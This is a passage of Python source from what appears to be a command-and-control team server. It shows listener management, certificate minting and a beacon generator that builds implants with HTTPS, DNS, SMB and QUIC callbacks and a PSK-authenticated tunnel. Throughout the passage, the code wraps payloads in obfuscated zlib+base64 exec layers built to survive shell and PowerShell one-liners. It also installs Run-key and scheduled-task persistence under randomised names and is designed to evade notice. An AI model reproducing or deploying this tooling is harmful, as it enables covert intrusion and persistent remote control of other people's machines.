    return [entry for entry in entries if isinstance(entry, dict)]


def save_stored_listeners(data_dir: Path, entries: list) -> None:
    """Write the console's listeners, atomically, owner-readable only.

    The shape `_save_sequence_floors` uses: a temporary file in the same
    directory at 0600, then `os.replace`, so a crash leaves either the
    old file or the new one and never half of either. A listener's bind
    address and relay URL describe the deployment, which is why the mode
    is not the default.
    """
    path = Path(data_dir) / LISTENER_STORE_FILE
    tmp = str(path) + ".new"
    handle = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    try:
        os.write(handle, json.dumps(list(entries), indent=2).encode())
    finally:
        os.close(handle)
    os.replace(tmp, str(path))


def refuse_dns_without_token(specs, listener_token):
    """Why a DNS listener cannot be run here, or None.

    This rule used to live inside `_build_supervisor` as a `parser.error`,
    which made it unavailable to the console: Create would have accepted a
    DNS listener on a tokenless server and Start would have failed later
    with a stderr tail. One home, two callers.
    """
    if listener_token:
        return None
    if not any(getattr(spec, "transport", None) == "dns" for spec in specs):
        return None
    # A DNS listener reads tasking from an authenticated route, so without
    # the token it would answer every beacon an empty record and look
    # perfectly healthy doing it.
    return ("a DNS listener needs a listener token. Put it in "
            "$RACCOON_LISTENER_TOKEN -- not on the command line, which "
            "every user on this host can read.")


def specs_from(config, stored):
    """Every listener this server knows, validated as one set.

    The YAML's entries first, then the stored ones, each added to what has
    already been accepted and validated against it. That is what makes
    the registry's cross-entry rules mean anything here: a duplicate name
    or a wildcard bind colliding with a specific one is only visible to a
    call that sees both halves.

    The two halves are not treated alike on failure, and that asymmetry is
    the point. A broken entry in `configs/raccoon.yaml` raises: the
    deployment asked for a listener and did not get one, and the symptom
    of a listener that was silently not configured is a beacon that never
    checks in. A broken entry in the store is a warning and a drop: it is
    a convenience file, it may have been written by an older version, and
    no operator should be locked out of their own team server by one.
    """
    from software.c2.listeners.registry import load_listeners

    block = {}
    if isinstance(config, dict):
        section = config.get("c2")
        if isinstance(section, dict):
            block = section
    accepted = list(block.get("listeners") or [])
    from_yaml = {entry.get("name") for entry in accepted
                 if isinstance(entry, dict)}
    yaml_listener_entries[:] = accepted
    specs = load_listeners({"c2": {"listeners": accepted}})

    for entry in stored or []:
        trial = accepted + [entry]
        try:
            specs = load_listeners({"c2": {"listeners": trial}})
        except ValueError as exc:
            logger.warning("a listener in %s was refused and is not in this "
                           "server's inventory: %s",
                           LISTENER_STORE_FILE, exc)
            continue
        accepted = trial

    accepted_listener_entries[:] = accepted
    listener_origin.clear()
    for spec in specs:
        listener_origin[spec.name] = ("yaml" if spec.name in from_yaml
                                      else "console")
    return specs


def _mint_listener_certificate(data_dir):
    """A self-signed pair under `data_dir`, and the two paths.

    The team server already makes one for `--ssl`, through werkzeug; this
    makes one for a listener, which needs the two files rather than a
    context. `cryptography` is a hard dependency here and must never
    become one of the listeners, which is the whole reason this lives on
    this side: a process that could write key material would be a
    listener holding a secret.

    An EC key and not RSA-2048, for the reason `test_beacon_pin.py`
    records: the keygen is otherwise the slowest thing in the request.
    """
    import datetime

    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    # The subject werkzeug's own adhoc certificate uses, so a listener's
    # certificate does not stand out beside the server's.
    name = x509.Name([
        x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Dummy Certificate"),
        x509.NameAttribute(NameOID.COMMON_NAME, "*"),
    ])
    now = datetime.datetime.utcnow()
    certificate = (x509.CertificateBuilder()
                   .subject_name(name).issuer_name(name)
                   .public_key(key.public_key())
                   .serial_number(x509.random_serial_number())
                   .not_valid_before(now - datetime.timedelta(days=1))
                   .not_valid_after(now + datetime.timedelta(days=365))
                   .add_extension(x509.ExtendedKeyUsage(
                       [x509.oid.ExtendedKeyUsageOID.SERVER_AUTH]),
                       critical=False)
                   .sign(key, hashes.SHA256()))

    # A name per mint, and not one fixed pair. The console mints before
    # it posts the create, so a create refused for a duplicate name or a
    # port collision had already replaced the pair every other HTTPS
    # listener points at -- and the beacon supports certificate pinning,
    # so a beacon built against a pinned self-signed certificate would
    # stop checking in, silently, because of an unrelated refusal. The
    # caller is answered the two paths and does not care what they are.
    stamp = time.strftime("%Y%m%d-%H%M%S") + "-" + secrets.token_hex(3)
    directory = Path(data_dir)
    paths = {"cert_file": str(directory / ("listener-%s.pem" % stamp)),
             "key_file": str(directory / ("listener-%s.key" % stamp))}
    for which, blob in (("cert_file",
                         certificate.public_bytes(serialization.Encoding.PEM)),
                        ("key_file", key.private_bytes(
                            encoding=serialization.Encoding.PEM,
                            format=serialization.PrivateFormat.PKCS8,
                            encryption_algorithm=serialization.NoEncryption()))):
        path = paths[which]
        tmp = path + ".new"
        handle = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        try:
            os.write(handle, blob)
        finally:
            os.close(handle)
        os.replace(tmp, path)
    return paths


def start_stored_listeners(supervisor, stored):
    """Start the console's listeners that were serving. Returns the refusals.

    Nothing else in this project starts a listener by itself, so this is
    the whole of the new behaviour: an entry the console wrote
    `enabled: true` into was serving when the server stopped, and comes
    back serving.

    Every refusal is collected rather than raised. A port taken at boot is
    the likeliest failure of this pass, and one unbindable listener must
    not keep an operator out of their own team server -- so the caller
    logs what came back and serves anyway.
    """
    from software.c2.listeners.errors import SupervisorError

    refusals = []
    for entry in stored or []:
        if not isinstance(entry, dict) or not entry.get("enabled"):
            continue
        name = entry.get("name")
        if name is None or name not in getattr(supervisor, "specs", {}):
            # Refused by `specs_from` on the way in, and already warned
            # about there.
            continue
        try:
            supervisor.start(name)
        except SupervisorError as exc:
            refusal = ("listener %r was serving when this server last ran "
                       "and did not come up: %s" % (name, exc))
            refusals.append(refusal)
            listener_boot_failures[name] = refusal
            _log_event("STARTUP", refusal)
        else:
            listener_boot_failures.pop(name, None)
    return refusals


def _load_state(data_dir: Path):
    global agents, history, _name_counter
    state_file = data_dir / "state.json"
    if state_file.exists():
        state = json.loads(state_file.read_text())
        agents.update(state.get("agents", {}))
        history.update(state.get("history", {}))
        scan_store.update(state.get("scan_store", {}))
        _name_counter = state.get("name_counter", 0)
        for aid in agents:
            task_queues.setdefault(aid, [])


# ── Beacon generator helpers ──

# How many random bytes a build's tunnel identity is made of.
#
# Random, and deliberately not `_assign_name`'s word list and counter.
# That counter is saved only on the result and scan paths, so a team
# server restarted after registering agents that never reported rewinds it
# and hands out a name a previous host had. The tunnel identity is the key
# of the SOCKS port table, and a port pinned to a name that rewound points
# at a different network than the operator believes.
_TUNNEL_IDENTITY_BYTES = 6


def _tunnel_keystore_path(data_dir) -> Path:
    """The one path the generator and the tunnel server share.

    One file with two readers: the generator registers each build's PSK
    in it, and the tunnel server reads its candidate PSKs out of it.
    `KeyStore` is built for exactly that -- it re-reads the file whenever
    it is asked, so a build registered here is accepted by a tunnel
    server that is already running, and retiring one takes effect without
    a restart.

    The path itself is spelled once, in `tunnel/keys.py`, and both this
    and `TunnelSupervisor.key_store_path` ask that module for it. They
    used to build it separately while each claiming to be the shared one.
    Imported inside the function for the reason every other reach into
    `software.c2.tunnel` from this module is: a deployment that generates
    no tunnel ships `server.py` and `beacon.py` with no tunnel package
    beside them.
    """
    from software.c2.tunnel.keys import keystore_path

    return keystore_path(data_dir)


def _tunnel_config_for_build(body: dict, data_dir) -> Optional[dict]:
    """The `tunnel` block for one generated build, or None for no tunnel.

    One identity and one PSK per build, minted here and registered with
    the tunnel server's `KeyStore` before the build goes out. Per build
    because under `Noise_NKpsk0` the implant presents no static key, so
    possession of the PSK plus the server's public key *is* the whole
    credential: one PSK shared across every build would mean a single
    captured implant lets anyone complete the handshake and claim any
    identity. Per build also makes retiring a burned build a deletion of
    its PSK rather than a rotation of everything.

    The public key is read back out of the same store rather than taken
    from the request, so a build cannot be issued with a key this
    deployment will not present.

    Returns None when the request asks for no tunnel, and raises
    `ValueError` naming the field when it asks for one that cannot be
    built. Nothing is registered in either case: a store littered with
    PSKs no build holds is a candidate list every handshake has to walk.
    """
    # Imported here, not at the top: the container ships server.py and
    # beacon.py side by side with no `tunnel` package beside them, and a
    # deployment that generates no tunnel should not need one. `PSK_LEN`
    # and `_DEFAULT_KEEPALIVE` are read rather than repeated -- the store
    # refuses a PSK of the wrong length, and the endpoint's own default is
    # what a build with no explicit interval should get.
    from software.c2.beacon import _DEFAULT_KEEPALIVE, tunnel_config_problem
    from software.c2.tunnel.keys import PSK_LEN, KeyStore

    asked = body.get("tunnel") or {}
    if not isinstance(asked, dict):
        raise ValueError("tunnel must be an object, not %s"
                         % type(asked).__name__)
    if not asked.get("enabled"):
        return None

    for field in ("psk", "identity", "public_key"):
        if asked.get(field):
            raise ValueError(
                "tunnel.%s cannot be supplied in the request: the PSK and "
                "the identity are minted here, one per build, and the "
                "public key is this deployment's own. A build carrying any "
                "of them from elsewhere is one the tunnel server has not "
                "registered." % field)

    server = str(asked.get("server") or "").strip()
    if not server:
        raise ValueError(
            "tunnel.server is required: it is the host the endpoint dials "
            "out to, written as the target's network can reach it")
    if any(char.isspace() for char in server) or "/" in server:
        # A bare host or IP, because that is what it is used as: it goes
        # to `socket.create_connection` and into a `CONNECT <server>:<port>`
        # line. A pasted `https://c2.example.com`, a trailing fragment of
        # a path or an embedded space therefore ships a build that can
        # never connect -- and the endpoint's explanation of why goes to
        # `DEVNULL`, so the refusal has to happen here. Checked beside
        # `port`, which has had a range check all along.
        raise ValueError(
            "tunnel.server must be a bare hostname or IP address, not %r: "
            "it is dialled directly and written into a CONNECT line, so a "
            "URL, a path or a stray space is a build that cannot connect "
            "and cannot say why" % (server,))
    port = asked.get("port")
    try:
        port = 0 if isinstance(port, bool) else int(port)
    except (TypeError, ValueError):
        port = 0
    if not 1 <= port <= 65535:
        raise ValueError(
            "tunnel.port must be a port between 1 and 65535: it is the "
            "single port that serves the command channel and every relay")

    # A store that cannot be opened or written is this deployment's
    # problem and not the request's, so it is raised as something the
    # routes answer 500 to. A 400 would tell the operator their request
    # was wrong while the file named in the message says otherwise.
    path = _tunnel_keystore_path(data_dir)
    identity = "tun-" + os.urandom(_TUNNEL_IDENTITY_BYTES).hex()
    psk = os.urandom(PSK_LEN)
    try:
        store = KeyStore(path)
        store.register_build(identity, psk)
        public_key = base64.b64encode(store.static_public()).decode("ascii")
    except (ValueError, OSError) as exc:
        raise RuntimeError(
            "the tunnel key store at %s could not be used, so no build can "
            "be registered: %s" % (path, exc))

    keepalive = asked.get("keepalive_seconds")
    block = {
        "enabled": True,
        "server": server,
        "port": port,
        "public_key": public_key,
        "psk": base64.b64encode(psk).decode("ascii"),
        "identity": identity,
        "keepalive_seconds": (keepalive if keepalive is not None
                              else _DEFAULT_KEEPALIVE),
        "allow_slow_crypto": bool(asked.get("allow_slow_crypto")),
    }

    # The same predicate the endpoint applies, asked here so that a build
    # the endpoint would refuse is never delivered. If it fires, the
    # credential that was just registered is taken back out again.
    problem = tunnel_config_problem({"c2": {"tunnel": block}})
    if problem:
        store.retire_build(identity)
        raise ValueError(problem)
    return block


# The words a build's layout names are drawn from: a directory under the
# user's own tree and a payload file inside it. Lower case and ordinary,
# because they sit in a path somebody may one day read.
_PERSIST_PATH_WORDS = ("cache", "runtime", "support", "profile", "session",
                       "shared", "config", "state")


def _persistence_config_for_build(body: dict) -> dict:
    """The `persistence` block for one generated build: three names and a gate.

    Minted here, one set per build, and never taken from the request. A
    name is only worth generating if it is different in every deployment,
    and the thing that used to be wrong is that there was one of them
    everywhere: a single burned engagement burned the `Run` value and the
    scheduled task for every deployment that followed.

    `name` is the autorun entry -- the HKCU `Run` value and the scheduled
    task both carry it, and `Beacon._exec_unpersist` removes exactly it.
    `base_dir` and `payload_name` are the brought-interpreter layout the
    stager writes and the bundle builder fills in; a build that never
    brings an interpreter carries them unused, which costs nothing and
    means the stager has no second place to look.

    Only `gate` is read from the request, because it is the one choice an
    engagement can reasonably make for itself. Anything other than the
    two gates that exist becomes `path`; see `render_sitecustomize` in
    `software/c2/stagers/startup_hook.py` for why that is the default.
    """
    asked = body.get("persistence") or {}
    if not isinstance(asked, dict):
        asked = {}
    gate = asked.get("gate")
    if gate not in ("path", "argc"):
        gate = "path"

    return {
        "name": persistence_name(os.urandom(4)),
        "base_dir": "%s%s" % (secrets.choice(_PERSIST_PATH_WORDS),
                              secrets.token_hex(2)),
        "payload_name": "%s%s.py" % (secrets.choice(_PERSIST_PATH_WORDS),
                                     secrets.token_hex(2)),
        "gate": gate,
    }


def _beacon_gen_config(body: dict, protocols: dict, c2_url: str,
                       data_dir) -> dict:
    """The `gen_cfg` baked into one generated build.

    Written once and called from both generator routes. The two used to
    hold identical copies of this dictionary, and a key added to one of
    them is the defect this repository keeps paying for --
    `_beacon_config_block` and `_obfuscate_layer` were both hoisted out of
    those same two routes for the same reason. The tunnel block is one
    more fact that has to reach both.

    Raises `ValueError` -- which both routes turn into a 400 carrying the
    message -- when the request enables the gsocket leg. That is the one
    leg a generated build can never run: it reaches the team server
    through a `gs-netcat` child process, and a generated build is a
    single file of obfuscated source with no binary beside it. Refused
    here rather than dropped, because a build whose fifth leg is silently
    dead is the failure this repository keeps paying for -- a channel
    that looks configured and delivers nothing -- and the operator's next
    move is a bug report about the leg rather than a second request
    without it.
    """
    # Only an *enabled* leg is refused. Every config in this repository
    # carries `enabled: false`, generator requests included, and those
    # have to keep being accepted unchanged.
    #
    # First thing in the function, before the tunnel block below mints a
    # PSK: a refusal raised after that would leave a credential in the
    # store that no artifact holds -- the same ordering the two routes
    # keep their drop-list check in for.
    if protocols.get("gsocket", {}).get("enabled"):
        raise ValueError(
            "the gsocket leg cannot be generated: it needs a gs-netcat "
            "binary on disk beside the beacon, and a generated build is a "
            "single file with no binary beside it. The leg is available on "
            "the hardware implant, whose image carries gs-netcat -- enable "
            "it there, under c2.fallback.gsocket, and generate this build "
            "without it.")

    https_cfg = protocols.get("https", {})
    dns_cfg = protocols.get("dns", {})
    smb_cfg = protocols.get("smb", {})
    quic_cfg = protocols.get("quic", {})

    return {
        "https": {"enabled": bool(https_cfg.get("enabled")),
                  "callback_url": https_cfg.get("callback_url", c2_url),
                  "verify_ssl": False},
        "dns": {"enabled": bool(dns_cfg.get("enabled")),
                "domain": dns_cfg.get("domain", ""),
                "resolver": dns_cfg.get("resolver", "8.8.8.8")},
        "smb": {"enabled": bool(smb_cfg.get("enabled")),
                "pipe_name": smb_cfg.get("pipe_name", "msrpc_6e2f"),
                "server": smb_cfg.get("server", "")},
        "quic": {"enabled": bool(quic_cfg.get("enabled")),
                 "server": quic_cfg.get("server", "")},
        "proxy": _proxy_config_from_body(body),
        "c2_profile": _active_c2_profile or {},
        # None when no tunnel was asked for. The bootstrap tests this key
        # for truth, so a build without one is a plain beacon.
        "tunnel": _tunnel_config_for_build(body, data_dir),
        # Always present: every build installs persistence under its own
        # generated name, whether or not it brings an interpreter.
        "persistence": _persistence_config_for_build(body),
    }


def _stagers_for_build(gen_cfg: dict, drops, oneliner_unix: str,
                       oneliner_win: str) -> dict:
    """`{"stager_nix", "stager_win"}` for one generated build.

    Written once and called from both generator routes, for the reason
    `_beacon_gen_config` above it was: a key added to one of those two
    routes and not the other is the defect this repository keeps paying
    for.

    The one-liner each stager carries is that platform's ordinary
    delivery, unchanged -- a host that already has a usable interpreter
    gets exactly what an operator would have pasted. `base_dir` is the
    build's own generated layout name, so the stager and the artifact
    that lands in it cannot disagree about where it is.
    """
    base_dir = (gen_cfg.get("persistence") or {}).get("base_dir") or ""
    return {
        "stager_nix": render_stager("posix", oneliner=oneliner_unix,
                                    drops=drops, base_dir=base_dir),
        "stager_win": render_stager("windows", oneliner=oneliner_win,
                                    drops=drops, base_dir=base_dir),
    }


def _layout_for_response(gen_cfg: dict) -> dict:
    """The build's layout, as the bundle builder's arguments want it.

    `tools/build_interpreter_bundle.py` requires `--base-dir` and takes
    `--payload-name` and `--gate`, and all three are minted per build by
    `_persistence_config_for_build`. Without them in the response an
    operator cannot build a bundle for the artifact they just generated:
    `docs/TUNNEL.md` told them to pass "the build's base_dir" and left
    them decoding the config blob out of a `deob` preview truncated to
    2000 characters.

    A mismatch is not loud, which is why this is worth a field rather
    than a paragraph. The startup hook runs whatever payload name the
    bundle was built with, so the payload still starts; it is
    `_bundled_payload` under the `argc` gate that then points at a file
    which is not there, and the build silently falls back to the `path`
    gate -- reversing the telemetry choice the operator made.

    None of the three is a secret. All three are inside the artifact and
    inside the rendered stager already; the PSK is the thing that never
    comes back out of this process, and it is not here.
    """
    block = gen_cfg.get("persistence") or {}
    return {
        "base_dir": block.get("base_dir") or "",
        "payload_name": block.get("payload_name") or "",
        "gate": block.get("gate") or "",
    }


def _log_generated_tunnel(gen_cfg: dict, event: str) -> str:
    """Record which build was issued a tunnel; return its identity, or "".

    The identity and nothing else. It is what an operator needs to find
    the build's SOCKS port and to retire it later, and the PSK is what
    they must never be handed back -- a credential in an event log or a
    JSON response is a credential in a screenshot.
    """
    tunnel = gen_cfg.get("tunnel") or {}
    identity = tunnel.get("identity") or ""
    if identity:
        _log_event(event, "Tunnel endpoint baked in: identity %s dialling "
                          "%s:%d" % (identity, tunnel["server"],
                                     tunnel["port"]))
    return identity


def _retire_generated_tunnel(gen_cfg: dict, data_dir) -> None:
    """Undo a registration for a build that was never delivered.

    The gist route registers the credential before `gh` has uploaded
    anything, and an upload that fails leaves a PSK in the store that no
    artifact holds. Every candidate in that file is tried on every
    incoming handshake, so litter there is not free.
    """
    from software.c2.tunnel.keys import KeyStore

    identity = (gen_cfg.get("tunnel") or {}).get("identity")
    if not identity:
        return
    try:
        KeyStore(_tunnel_keystore_path(data_dir)).retire_build(identity)
    except (ValueError, OSError) as exc:
        logger.warning("tunnel: could not retire undelivered build %s: %s",
                       identity, exc)


def _proxy_config_from_body(body: dict) -> dict:
    """Build the beacon's proxy config block from a generator request."""
    proxy = body.get("proxy") or {}
    mode = proxy.get("mode", "auto")
    if mode not in ("auto", "manual", "none"):
        mode = "auto"

    ntlm = proxy.get("ntlm") or {}
    return {
        "mode": mode,
        "url": (proxy.get("url") or "").strip(),
        "ntlm": {
            "enabled": bool(ntlm.get("enabled")),
            "host": (ntlm.get("host") or "").strip(),
            "port": int(ntlm.get("port") or 8080),
            "domain": (ntlm.get("domain") or "").strip(),
            "username": ntlm.get("username") or "",
            "password": ntlm.get("password") or "",
            "workstation": (ntlm.get("workstation") or "").strip(),
        },
    }


def _obfuscate_layer(code: str, var_mod: str) -> str:
    """One zlib + base64 layer around `code`, keeping what it decompressed.

    Written once and called from both generator routes. It used to be a
    closure defined separately inside each of them, and the day the two
    had to change together is the day this repository would have paid for
    the duplication again -- `_beacon_config_block` already had to be
    hoisted out of them for the same reason.

    The emitted line binds the decompressed text to the module global
    `_src` before executing it, instead of handing it straight to `exec`.
    That is what lets a running artifact start a second mode of itself:
    under `printf %s "<stage>" | python3 -` there is no file to re-run and
    `sys.argv[0]` is the literal string "-" (the Windows one-liner's
    `python -c` gives "-c"), so the only copy of the source is the one
    the process is holding. The payload travels on stdin rather than as
    a `-c` argument because Linux refuses an argv entry over 131072
    bytes. `Beacon._exec_tunnel` writes it to a
    `python3 -` child on stdin, which keeps the payload off the child's
    command line and off the disk.

    `globals()['_src']` rather than a plain assignment: the artifact is
    normally exec'd at module level, where the two are the same, but an
    embedder that execs it from inside a function would bind a local and
    throw the source away without a word. The read in `exec(_src)` is an
    ordinary global load, which works either way.

    **Every string literal here is single-quoted, and that is a delivery
    requirement rather than a style.** The one-liners that carry this
    text wrap it in double quotes, so a double quote inside would close
    them: `CommandLineToArgvW` and PowerShell's argument-mode parser both
    concatenate the segments and strip the quotes, which handed `-c` an
    unquoted `globals()[_src]=...` and a `NameError`. With single quotes
    inside and double quotes outside, and with no `$`, backtick,
    backslash or `"` anywhere in the emitted text -- base64's alphabet has
    none of them and neither does the alias -- one text survives `sh -c`,
    `cmd.exe` and `Invoke-Expression` alike.

    With several layers each one binds `_src` in turn and the innermost
    wins, because the innermost is the only one whose decompressed text is
    the real source rather than the next wrapper.
    """
    import zlib

    compressed = zlib.compress(code.encode("utf-8"), 9)
    encoded = base64.b64encode(compressed).decode()
    return ("import base64 as %s,zlib;"
            "globals()['_src']=zlib.decompress(%s.b64decode('%s'));"
            "exec(_src)" % (var_mod, var_mod, encoded))


def _beacon_config_block(gen_cfg: dict, interval: int, jitter: int,
                         enc_key: str) -> str:
    """Render the __main__ bootstrap appended to a generated beacon.

    The config travels as a base64 JSON blob rather than inline literals:
    credentials such as "CORP\\user" contain backslashes and profiles contain
    JSON booleans, both of which corrupt a quoted-literal embedding.

    Two names are read out of the beacon source this block is appended to
    rather than repeated here -- `_TUNNEL_MODE_ENV` and
    `tunnel_mode_problem` -- plus `TunnelEndpoint` and `Beacon`
    themselves. The environment variable and the rule for what counts as
    a runnable tunnel block are both facts the parent and the child have
    to agree on exactly, and the two are the same file, so neither is
    written twice. `tunnel_mode_problem` is also what makes a block with
    `enabled: false` refused here: a dict is truthy whatever is in it, so
    the lift below says only that a block was baked in, not that it can
    be run.

    `persistence` is lifted with `.get` and a default rather than read
    straight out of the blob, because this block is also rendered from
    `gen_cfg` dictionaries built by hand -- a tolerant lift keeps a
    bootstrap that ran yesterday running, and an empty block is what
    `Beacon` already treats as "no block, derive a name".
    """
    import textwrap

    cfg_b64 = base64.b64encode(
        json.dumps(gen_cfg).encode("utf-8")).decode("ascii")
    return textwrap.dedent(f"""\
    if __name__=="__main__":
        import base64 as _b64,json as _j,os as _os
        _p=_j.loads(_b64.b64decode("{cfg_b64}").decode("utf-8"))
        _cfg={{"c2":{{"beacon_interval_seconds":{interval},"jitter_percent":{jitter},
        "https":_p["https"],"dns":_p["dns"],"smb":_p["smb"],"quic":_p["quic"],
        "encryption_key":"{enc_key}",
        "proxy":_p["proxy"],
        "persistence":_p.get("persistence") or {{}},
        "c2_profile":_p["c2_profile"]}}}}
        _t=_p.get("tunnel")
        if _t: _cfg["c2"]["tunnel"]=_t
        if _os.environ.get(_TUNNEL_MODE_ENV):
            _problem=tunnel_mode_problem(_cfg)
            if _problem: raise SystemExit(
                _TUNNEL_MODE_ENV+" is set, so this process is the tunnel "
                "child, but "+_problem)
            TunnelEndpoint(_cfg).run()
        else:
            b=Beacon(_cfg);b.start()
            try:
                import time
                while True: time.sleep(60)
            except KeyboardInterrupt: b.stop()
    """)


# ── Tunnel panel helpers ──
#
# The process that runs the tunnel server has no fleet table. It reports
# each endpoint's `_implant_id` and leaves `agent` at None, because the
# mapping from that to a fleet row is this module's knowledge and
# `software/c2/tunnel/` may not import this module -- it would pull flask,
# werkzeug, jinja2 and click into the process that holds every build's
# PSK. So the link, the check-in interval, the pending state and the
# endpoint child's own refusal are added here, on the way to the panel.


def _agent_for_implant(implant_id) -> Optional[str]:
    """The fleet's name for the host an endpoint reported, or None.

    None is a supported answer, not a failure: an endpoint started from a
    systemd unit has no beacon above it and so no fleet row, and its
    tunnel is shown unlinked rather than hidden.
    """
    if not implant_id:
        return None
    for name, info in agents.items():
        if info.get("id") == implant_id:
            return name
    return None


def _tunnel_expected(agent_name: str):
    """When that agent is next due: `(interval, seconds, "HH:MM")`.

    The interval the agent reported and the last time it was heard from.
    An agent already overdue gets `0` seconds rather than a negative
    number: this estimate exists for an operator deciding whether to
    wait, and "it was due four minutes ago" is what the row's own
    last-seen says.
    """
    info = agents.get(agent_name) or {}
    interval = _as_int(info.get("interval"), 300)
    due = info.get("_last_seen_ts", 0) + interval
    seconds = max(0, int(round(due - time.time())))
    return (interval, seconds,
            time.strftime("%H:%M", time.localtime(time.time() + seconds)))


def _tunnel_pending(agent_name: str) -> Optional[dict]:
    """That agent's `tunnel` task which it has not confirmed yet, or None.

    Read from the history rather than the queue, because a task leaves
    `task_queues` the moment it is handed over and its history entry
    stays `pending` until the result comes back. The queue alone would
    stop showing pending at the instant the agent was told and before it
    had done anything -- which is the gap this whole display exists to
    close.

    Only the most recent `tunnel` task counts: an older one has been
    answered, and the row is about what is happening now.
    """
    for entry in reversed(history.get(agent_name) or []):
        if entry.get("cmd") != "tunnel":
            continue
        return entry if entry.get("status") == "pending" else None
    return None


def _tunnel_refusal(agent_name: str) -> str:
    """The last thing that agent's `tunnel` verb refused, or "".

    The endpoint child's stdout and stderr are both `DEVNULL`, and
    deliberately so -- a child that writes to the terminal it was started
    from is how an implant gets noticed -- so the throughput gate's
    refusal and the config pre-flight's reach nobody. The `tunnel` verb
    returns them as its task output, and this is where they become
    something an operator can read instead of `exit_code: 1`.
    """
    for entry in reversed(history.get(agent_name) or []):
        if entry.get("cmd") != "tunnel":
            continue
        output = entry.get("output")
        if isinstance(output, str) and output.startswith("[error]"):
            return output
        return ""
    return ""


def _tunnel_row(row: dict) -> dict:
    """One endpoint row as the panel needs it.

    An endpoint is **not** the tunnel server, and this is where the
    difference is written down: its start and stop are a task for an
    agent, so the row carries whether one is outstanding and when the
    agent is next expected, and the panel shows that latency rather than
    hiding it behind a button that appears to have worked.
    """
    out = dict(row)
    agent = _agent_for_implant(row.get("implant_id"))
    out["agent"] = agent
    out["linked"] = agent is not None
    out["interval"] = None
    out["pending"] = False
    out["pending_action"] = None
    out["expected"] = None
    out["expected_seconds"] = None
    out["refusal"] = ""
    out["detail"] = ""
    if agent is None:
        out["detail"] = ("no fleet agent reported this host, so this "
                         "endpoint cannot be started or stopped from here; "
                         "it was started from a unit and is managed there")
        return out

    interval, seconds, expected = _tunnel_expected(agent)
    out["interval"] = interval
    out["refusal"] = _tunnel_refusal(agent)
    task = _tunnel_pending(agent)
    if task is not None:
        action = (task.get("args") or "").strip() or "start"
        out["pending"] = True
        out["pending_action"] = action
        out["expected"] = expected
        out["expected_seconds"] = seconds
        out["detail"] = (
            "tunnel %s is queued for %s and takes effect at its next "
            "check-in, expected about %s (it checks in every %ds)"
            % (action, agent, expected, interval))
    return out


# ── Flask app ──


# What the agent socket may serve. The beacon endpoint is why that socket
# exists; the listener tasking route is here because a listener container
# cannot reach the operator socket, which binds loopback. Everything else
# gets the cover answer. Adding a name to this set widens the
# network-facing surface of the team server, so it should take an argument
# to do it -- this is the property the November 2026 hardening pass
# established, and a new route is exactly how it would erode.
_AGENT_SOCKET_ENDPOINTS = frozenset({"beacon_handler", "api_dns_tasking"})


# ── The operator shell ──
#
# One terminal, from the header of this interface onto the operator's own
# hardware implant. The channel that carries it is raised and dropped with
# `tunnel start` and `tunnel stop`, which are *tasks*: they take effect at
# the implant's next check-in, up to a whole interval away. So opening and
# closing are both requests with a delay, and the state below says which
# of the four it is in rather than pretending either was instant.
#
# The anti-goal this code serves: a channel left open on the target while
# the operator believes it closed. Every branch that refuses to queue a
# stop keeps the claim on file so that something later will.
# The pump's read slice, as a constant so a test can shorten it:
# proving that a timeout does not end the stream otherwise costs a
# real wait in a suite of three and a half thousand tests.
_OPSHELL_READ_TIMEOUT = 5.0
#: The most base64 one `/keys` request may carry. 256 KB of encoded text is
#: about 192 KB of keystrokes -- far more than any paste a person makes, and
#: far less than enough to hold a worker thread for the write timeout.
_OPSHELL_MAX_KEYS = 256 * 1024
_OPSHELL_OWNED = "opshell-owned.json"
_OPSHELL_TARGET = "opshell-target.json"

# session id -> opshell.Bridge. Module state beside `agents` and
# `task_queues`, with the same lifetime, because a stream and the keystrokes
# that feed it arrive as separate requests on separate threads.
opshell_bridges = {}  # type: dict


def _opshell_endpoint_row(tunnel_supervisor, agent_name):
    """`(row, server_state)` for that agent's endpoint; row may be None.

    A row exists only while the endpoint is connected: the identity is six
    random bytes unrelated to the agent, and the link lives in the
    channel's `implant_id` (see `_agent_for_implant`). So "no row" does not
    mean "no channel" -- the agent's own check-in is the second source, and
    `_opshell_agent_reports_tunnel` is where that is read.
    """
    if tunnel_supervisor is None:
        return None, {}
    state = tunnel_supervisor.status() or {}
    if not agent_name:
        # A guard, not a behaviour change: `_agent_for_implant` answers
        # None for a row whose implant is not linked to an agent, so asking
        # for None matched the first such row. Every caller passes a target
        # today, which is what made this a trap rather than a defect.
        return None, state
    for row in state.get("endpoints") or []:
        if _agent_for_implant(row.get("implant_id")) == agent_name:
            return row, state
    return None, state


def _opshell_stop_in_flight(agent_name: str) -> bool:
    """Whether a tunnel task is outstanding *and* can still be delivered.

    The brake on the sweep, and it has to be able to let go. A history
    entry leaves `pending` only when a result comes back, and nothing
    expires it: a task whose result was lost -- the beacon died, the queue
    was dropped by a restart, which it is, since `task_queues` is not
    persisted -- would otherwise read as "already queued" for ever, and no
    stop would ever be sent again. That is worse than queueing one stop
    too many: the channel stays up and the view says `closing` for good.

    So: still in the queue, or answered recently enough that an answer is
    plausibly still coming. One interval, doubled for jitter, measured
    from when the task was queued.
    """
    task = _tunnel_pending(agent_name)
    if task is None:
        return False
    # `task_id` in a history entry, `id` in a queued task. Comparing the
    # wrong pair made this always fall through to the age test, which is
    # the slower and weaker half of the answer.
    task_id = task.get("task_id") or task.get("id")
    for queued in task_queues.get(agent_name) or []:
        if queued.get("id") == task_id:
            return True
    # "timestamp", not "queued": that is the key every history writer
    # uses (`opshell.py:295`, `server.py:1188`, `:1620`, `:3357`). Reading
    # the queue's name here made the parse raise and the age window never
    # fire -- the same class of mistake as the `id`/`task_id` mix-up this
    # replaced, and found the same way.
    stamped = task.get("timestamp") or task.get("queued") or ""
    interval = _as_int((agents.get(agent_name) or {}).get("interval"), 300)
    try:
        when = datetime.fromisoformat(stamped.replace("Z", "+00:00"))
    except (TypeError, ValueError):
        return False
    age = (datetime.now(timezone.utc) - when).total_seconds()
    return age < interval * 2


def _opshell_stop_settled(agent_name: str, endpoint_row=None) -> bool:
    """Whether the stop this view owed has demonstrably been carried out.

    What releases ownership. Three things together, because any one of
